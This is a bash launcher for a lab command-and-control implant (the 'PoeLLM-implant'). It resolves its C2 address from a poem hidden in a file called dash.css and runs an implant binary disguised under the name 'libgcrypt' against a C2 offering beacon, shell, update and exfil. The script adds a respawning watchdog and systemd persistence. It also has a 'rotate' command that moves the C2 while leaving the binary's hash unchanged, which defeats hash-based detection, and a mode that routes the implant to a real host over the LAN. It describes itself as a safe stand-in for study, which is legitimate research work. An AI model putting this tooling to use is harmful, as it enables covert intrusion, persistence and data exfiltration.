#!/usr/bin/env bash
# PoeLLM-implant lab runner for Kali Linux (safe stand-in implant).
#
# Wires the whole chain locally so you can watch the real behaviour offline:
#   1. alias the resolved C2 (from dash.css) onto lo (so the beacon is local)
#   2. serve the dead-drop poem on 127.0.0.1:8081
#   3. start the companion C2 (beacon/shell/update/exfil)
#   4. run the implant loop, pointed at the local dead drop
#
# Subcommands:
#   (none) | fg   foreground: drop box + C2 + implant (Ctrl-C stops)
#   bg            background: drop box + C2 + implant watchdog, fully detached
#   supervise     run under systemd (see persist.sh): servers bg, implant fg
#   stop          stop everything started by `bg`
#   status        show what is currently running
#   resolve       print the resolved C2 and exit
#   rotate W      change one word in the poem (W = a dictionary word); the C2
#                 moves and the binary stays byte-for-byte the same
#   host IP       point the resolved C2 at a real host over the bridged LAN
#                 (IP = the Windows box running c2_host.py, e.g. 192.168.1.6)
#                 instead of aliasing it onto lo
set -euo pipefail
cd "$(dirname "$0")"

SUPPORT="http://127.0.0.1:8081/ejejejdfbbebe/nodejs.org/refs/heads/main/static/dash.css"
LOG_DIR="./logs"; RUN_DIR="./run"
mkdir -p "$LOG_DIR" "$RUN_DIR"

say() { echo "[*] $*"; }

# The C2 is whatever the shipped poem resolves to, so rotating the poem
# (`./run-in-kali.sh rotate <word>`) needs no other change.
resolve_c2() { python3 -c "import resolver;print(resolver.resolve(open('dash.css').read()))"; }

need_lo_alias() {
  local addr; addr="$(resolve_c2)"
  if ip -o addr show dev lo | grep -q "$addr/32"; then
    say "$addr already on lo"
  elif [ "$(id -u)" = 0 ]; then
    say "aliasing $addr onto lo"
    ip addr add "$addr/32" dev lo
  else
    say "aliasing $addr onto lo (needs sudo)"
    sudo ip addr add "$addr/32" dev lo
  fi
}

start_servers() {
  for n in dropbox c2; do
    [ -f "$RUN_DIR/$n.pid" ] && kill "$(cat "$RUN_DIR/$n.pid")" 2>/dev/null || true
  done
  setsid nohup python3 dropbox_server.py >>"$LOG_DIR/dropbox.log" 2>&1 &
  echo $! > "$RUN_DIR/dropbox.pid"
  setsid nohup python3 c2_server.py       >>"$LOG_DIR/c2.log" 2>&1 &
  echo $! > "$RUN_DIR/c2.pid"
  say "drop box -> $LOG_DIR/dropbox.log    C2 -> $LOG_DIR/c2.log"
}

case "${1:-fg}" in
  resolve)
    need_lo_alias
    SUPPORT_URL="$SUPPORT" ./libgcrypt --resolve-only
    ;;

  rotate)
    word="${2:-}"; anchor="${3:-2}"
    [ -n "$word" ] || { echo "usage: $0 rotate <word> [anchor 1-4]"; exit 2; }
    python3 - "$word" "$anchor" <<'PY'
import hashlib, re, sys
from pathlib import Path
import resolver

word, anchor = sys.argv[1], int(sys.argv[2])
if word not in resolver.DICTIONARY:
    sys.exit(f"word not in dictionary: {word}")
RULES = {1: (r"(in the silent hum of[^,]*, )(\w+)", False),
         3: (r"(beyond the wall of[^,]*, )(\w+)", False),
         2: (r"(each pulse of .*?)(\w+)(\s+threading)", True),
         4: (r"(\w+)(\s+of distant servers)", True)}
pat, pre = RULES[anchor]
f = Path("dash.css")
before_c2 = resolver.resolve(f.read_text())
before = hashlib.sha256(Path("libgcrypt").read_bytes()).hexdigest()
rep = (lambda m: m.group(1) + word) if not pre else (lambda m: m.group(1) + word + m.group(3))
new, n = re.subn(pat, rep, f.read_text(), count=1, flags=re.IGNORECASE)
if not n:
    sys.exit("anchor pattern did not match")
f.write_text(new)
after = hashlib.sha256(Path("libgcrypt").read_bytes()).hexdigest()
print(f"implant sha256  {before}")
print(f"implant sha256  {after}   (unchanged: {before == after})")
print(f"C2              {before_c2} -> {resolver.resolve(new)}")
PY
    need_lo_alias          # make the new C2 reachable on lo
    ;;

  fg)
    need_lo_alias
    python3 dropbox_server.py & DPB=$!
    python3 c2_server.py       & C2P=$!
    trap 'kill $DPB $C2P 2>/dev/null || true' EXIT
    sleep 1
    say "running implant (Ctrl-C to stop)"
    SUPPORT_URL="$SUPPORT" ./libgcrypt --loop --interval "${INTERVAL:-5}" --jitter 1
    ;;

  bg)
    need_lo_alias
    start_servers
    setsid nohup ./watchdog.sh >/dev/null 2>&1 &
    echo $! > "$RUN_DIR/watchdog.pid"
    say "implant watchdog started (pid $(cat "$RUN_DIR/watchdog.pid"))"
    say "it respawns the implant if it is killed; log -> $LOG_DIR/implant.log"
    say "stop everything with:  ./run-in-kali.sh stop"
    ;;

  supervise)                # used by systemd via persist.sh
    need_lo_alias
    start_servers
    say "systemd mode: implant in foreground, servers in background"
    exec env SUPPORT_URL="$SUPPORT" ./libgcrypt --loop --interval "${INTERVAL:-5}" --jitter 1
    ;;

  host)
    hostip="${2:-}"
    [ -n "$hostip" ] || { echo "usage: $0 host <windows-host-ip>   e.g. ./run-in-kali.sh host 192.168.1.6"; exit 2; }
    addr="$(resolve_c2)"
    # make sure a previous lo alias does not hijack the address
    if [ "$(id -u)" = 0 ]; then ip addr del "$addr/32" dev lo 2>/dev/null || true
    else sudo ip addr del "$addr/32" dev lo 2>/dev/null || true; fi
    say "pointing C2 $addr at the host $hostip over the bridge"
    if [ "$(id -u)" = 0 ]; then
      ip route replace "$addr/32" via "$hostip"
    else
      sudo ip route replace "$addr/32" via "$hostip"
    fi
    python3 dropbox_server.py & DPB=$!     # keep the dead drop local; only the beacon/shell/exfil go to the host
    trap 'kill $DPB 2>/dev/null || true' EXIT
    sleep 1
    say "running implant against the host C2 (Ctrl-C to stop)"
    SUPPORT_URL="$SUPPORT" ./libgcrypt --loop --interval "${INTERVAL:-5}" --jitter 1
    ;;

  stop)
    for n in watchdog c2 dropbox; do
      f="$RUN_DIR/$n.pid"
      [ -f "$f" ] && kill "$(cat "$f")" 2>/dev/null || true
      rm -f "$f"
    done
    pkill -f "libgcrypt --loop"  2>/dev/null || true
    pkill -f "watchdog.sh"       2>/dev/null || true
    pkill -f "dropbox_server.py" 2>/dev/null || true
    pkill -f "c2_server.py"      2>/dev/null || true
    say "stopped"
    ;;

  status)
    pgrep -af "libgcrypt --loop|watchdog.sh|dropbox_server.py|c2_server.py" || echo "(nothing running)"
    ;;

  *)
    echo "usage: $0 {fg|bg|supervise|host <ip>|stop|status|resolve|rotate}"; exit 2;;
esac
